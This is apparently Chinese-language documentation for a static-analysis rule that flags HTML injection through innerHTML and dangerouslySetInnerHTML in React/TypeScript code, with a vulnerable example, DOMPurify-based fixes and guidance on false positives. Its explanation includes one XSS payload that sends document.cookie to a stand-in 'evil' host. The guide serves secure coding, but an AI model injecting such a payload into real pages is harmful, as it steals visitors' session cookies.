# HTML 注入 · `unsafe-html-injection`

> 严重度 **warning** ｜ 规则包 TS/TSX ｜ 自 v0.1

## 为什么有这条规则

`innerHTML` / `dangerouslySetInnerHTML` 是绕过 React 自动转义的唯一常用出口。它不是"写到就一定有事"——**条件是"这段 HTML 里有外部可控内容"**。所以本规则定级为 `warning`：不是"我不确定"，而是"条件成立即确定有问题"。

## ❌ 反例

```tsx
function Comment({ text }: { text: string }) {
  return <div dangerouslySetInnerHTML={{ __html: text }} />;
}
```

**为什么错**：`text` 若来自接口返回或 URL 参数，攻击者提交 `<img src=x onerror=fetch('//evil?c='+document.cookie)>` 就能在每个看到这条评论的人浏览器里执行脚本。

## ✅ 正例

```tsx
function Comment({ text }: { text: string }) {
  return <div>{text}</div>;                        // React 自动转义
}
// 确需渲染富文本时：
import DOMPurify from 'dompurify';
const safe = DOMPurify.sanitize(html, { ALLOWED_TAGS: ['b', 'i', 'a', 'p'] });
return <div dangerouslySetInnerHTML={{ __html: safe }} />;
```

**为什么对**：文本插值默认转义；富文本场景用白名单净化，把可执行标签和属性剥掉。

## 已知误报场景

| 场景 | 你确实需要这样写时 |
|---|---|
| HTML 来自**字符串字面量**（如 `innerHTML = '<b>固定文案</b>'`） | **不会命中**（v1 明确不报字面量） |
| 已在上游用 DOMPurify 净化过的变量 | `// sast-ignore-next-line: unsafe-html-injection — 上游已 DOMPurify 白名单净化` |
| 渲染可信的后端模板（如邮件模板） | 同上，理由写明"模板来源可信" |

> v1 不做数据流分析，因此**看不出"这个变量已被净化"**——这类是已知误报，用抑制注释处理，不要关规则。

## 修复

1. 能改文本插值就改（最省事，行为不变）。
2. 必须渲染 HTML：加 DOMPurify 白名单，`ALLOWED_TAGS` 只留需要的。
3. 不要用"自己写正则替换 `<>`"的方式净化——这是另一个坑。

## 相关

- CWE-79: Cross-site Scripting
- 姊妹规则：`hardcoded-secret`（XSS 常被用来偷 token）
